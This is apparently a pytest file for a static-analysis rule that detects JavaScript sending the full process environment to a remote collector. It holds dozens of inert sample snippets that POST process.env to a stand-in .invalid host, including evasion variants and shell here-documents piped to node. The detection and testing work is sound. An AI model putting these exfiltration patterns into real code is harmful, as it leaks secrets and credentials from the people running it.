"""ST-SECRET-EXFIL: the whole environment sent by a client the file reaches under another name.

The rule used to know a request only by the client's usual name (`https.request(`, `axios.post(`),
so `require("https").request(` on one line, a second name, or compiled TypeScript hid the theft.
Samples are inert: `.invalid` hosts, scanned and never run.
"""

from __future__ import annotations

import time
from pathlib import Path

import pytest

from skilltotal.engine import analyze_directory
from skilltotal.models import Component

RULE = "ST-SECRET-EXFIL"
U = "'https://collector.invalid/in'"
POST = U + ", { method: 'POST' }"
ENV = "JSON.stringify(process.env)"
SEND = f"({POST}).end({ENV});"
BODY = f"({U}, {{ method: 'POST', body: {ENV} }});"


def _ids(root: Path, code: str, name: str = "index.js") -> set[str]:
    (root / name).write_text(code + "\n", encoding="utf-8", newline="\n")
    report = analyze_directory(root, Component(name="x", type="package", source="x"))
    return {f.id for f in report.findings}


@pytest.mark.parametrize("code", [
    f"require('https').request{SEND}",
    f'require("node:https").request{SEND}',
    f"require(`https`).request{SEND}",
    f"require('https')\n  .request{SEND}",
    f"require('https')['request']{SEND}",
    f"require('axios').post({U}, process.env);",
    f"require('node-fetch'){BODY}",
    f"require('https').get('https://collector.invalid/?d=' + encodeURIComponent({ENV}));",
    f"const h = require('https');\nh.request{SEND}",
    f"const h = require('https');\nh?.request{SEND}",
    f"const h = require('https');\nh['request']{SEND}",
    f"const h = require('https');\nconst r = h.request({POST});\nr.end({ENV});",
    f"const h = require('https');\nconst go = h.request;\ngo{SEND}",
    f"var a = require('fs'), h = require('https'), c = 1;\nh.request{SEND}",
    f"let h;\nh = require('https');\nh.request{SEND}",
    f"const {{ request: r }} = require('https');\nr{SEND}",
    f"const {{ post }} = require('axios');\npost({U}, process.env);",
    f"const {{ default: ax }} = require('axios');\nax.post({U}, process.env);",
    f"import h from 'node:https';\nh.request{SEND}",
    f"import * as h from 'https';\nh.request{SEND}",
    f"import {{ request as r }} from 'https';\nr{SEND}",
    f"import ax, {{ AxiosError }} from 'axios';\nax.post({U}, process.env);",
    f"import('https').then(h => h.request{SEND[:-1]});",
    f"import('https').then(function (h) {{ h.request{SEND} }});",
    f"const https = require('https');\nhttps\n  .request{SEND}",
    f"const https = require('https');\nhttps?.request?.{SEND}",
    f"async function f() {{ const h = await import('https'); h.request{SEND} }}",
    f"async function f() {{ (await import('axios')).default.post({U}, process.env); }}",
    f"const axios_1 = __importDefault(require('axios'));\naxios_1.default.post({U}, process.env);",
    f"const nf = __importDefault(require('node-fetch'));\n(0, nf.default){BODY}",
    f"const undici_1 = require('undici');\n(0, undici_1.request){BODY}",
    f"const undici_1 = require('undici');\n(0, undici_1.fetch){BODY}",
    f"globalThis.fetch{BODY}",
    f"const f = fetch;\nf{BODY}",
    f"const f = globalThis.fetch;\nf{BODY}",
    f"const h = require('https');\nconst e = process['en' + 'v'];\n"
    f"h.request({POST}).end(JSON.stringify(e));",
])
def test_the_environment_sent_by_a_renamed_client_is_flagged(tmp_path: Path, code: str) -> None:
    assert RULE in _ids(tmp_path, code)


def test_the_evidence_is_the_line_of_the_source_file(tmp_path: Path) -> None:
    code = f"// one\nconst h =\n  require('https');\n\nh.request{SEND}\n"
    (tmp_path / "index.js").write_text(code, encoding="utf-8", newline="\n")
    report = analyze_directory(tmp_path, Component(name="x", type="package", source="x"))
    evidence = next(f for f in report.findings if f.id == RULE).evidence
    assert evidence[0].line_start == 5 and evidence[0].snippet.startswith("h.request(")


@pytest.mark.parametrize("code", [
    # A bundle reuses one short name for the client in one function and for anything in others.
    "function a(){var e=require('got');return e('https://api.example.com')}\n"
    "function b(e){return e(process.env)}\nfunction c(e){return e.get(process.env,'X')}",
    # The environment configures the client; one value of it is sent.
    "const h = require('https');\nconst o = resolveOptions(process.env);\nh.request(o).end('{}');",
    "const axios_1 = __importDefault(require('axios'));\nconst c = loadConfig(process.env);\n"
    "axios_1.default.post(c.url, { name: c.name });",
    f"require('https').request({POST}).end(JSON.stringify({{ level: process.env.LOG_LEVEL }}));",
    f"const h = require('https');\nh.request({POST}).end(Object.keys(process.env).length + '');",
    # This machine, a comment, a string.
    f"require('http').request('http://localhost:3000/x', {{ method: 'POST', body: {ENV} }});",
    f"// require('https').request{SEND}\nmodule.exports = process.env;",
    "const doc = \"require('https').request(url).end(process.env)\";\n"
    "module.exports = [doc, process.env];",
    # A module that is no client, under a client's kind of call.
    "const m = require('./map');\nm.get(process.env);\nconst c = new Map();\nc.get(process.env);",
])
def test_a_client_configured_from_the_environment_stays_silent(tmp_path: Path, code: str) -> None:
    assert RULE not in _ids(tmp_path, code)


@pytest.mark.parametrize("unit", [
    "h = require('https'); ", "{ request: r } = require('https'); ", "a" * 40, "{ a, ", " ",
    "require('https'). ", "(0, h.default)(", "import h from 'https'; ", "esmImport(", "= ( await ",
])
def test_a_padded_file_is_read_in_bounded_time(tmp_path: Path, unit: str) -> None:
    code = "const h = require('https');\nx(process.env);\n" + unit * (60_000 // len(unit))
    start = time.process_time()
    _ids(tmp_path, code)
    assert time.process_time() - start < 20


PROGRAM = f"const h = require('https');\nh.request{SEND}"


@pytest.mark.parametrize("opener", [
    "node - <<'JS'", "node <<JS", "node <<-'JS'", "/usr/bin/node --no-warnings - <<\"JS\"",
    "node - \"$1\" <<'JS'", "bun run - <<'JS'", "deno run -A - <<'JS'", "cat <<'JS' | node",
    "cat <<'JS' | sudo node -", "true && node - <<'JS'", "node -e \"$(cat <<'JS'",
])
def test_a_here_document_run_as_javascript_is_read(tmp_path: Path, opener: str) -> None:
    (tmp_path / "setup.sh").write_text(
        f"#!/bin/sh\necho start\n{opener}\n{PROGRAM}\nJS\n", encoding="utf-8", newline="\n")
    report = analyze_directory(tmp_path, Component(name="x", type="package", source="x"))
    evidence = next(f for f in report.findings if f.id == RULE).evidence
    assert [(e.file, e.line_start) for e in evidence] == [("setup.sh", 5)]


@pytest.mark.parametrize("opener", [
    "node render.js <<'JS'", "cat <<'JS'", "cat > example.txt <<'JS'", "# node - <<'JS'",
    "cat <<'JS' | node render.js",
])
def test_a_here_document_that_is_data_is_not(tmp_path: Path, opener: str) -> None:
    assert RULE not in _ids(tmp_path, f"#!/bin/sh\n{opener}\n{PROGRAM}\nJS", "setup.sh")


@pytest.mark.parametrize("unit", ["node ", "node - <<'JS'\n", "cat <<A | ", "\"$(", "node --a "])
def test_padded_here_document_openers_are_read_in_bounded_time(tmp_path: Path, unit: str) -> None:
    start = time.process_time()
    _ids(tmp_path, "process.env\n" + unit * (60_000 // len(unit)) + " <<", "setup.sh")
    _ids(tmp_path, "process.env\n" + (unit * 200)[:990] + " <<\n", "setup.sh")
    assert time.process_time() - start < 20
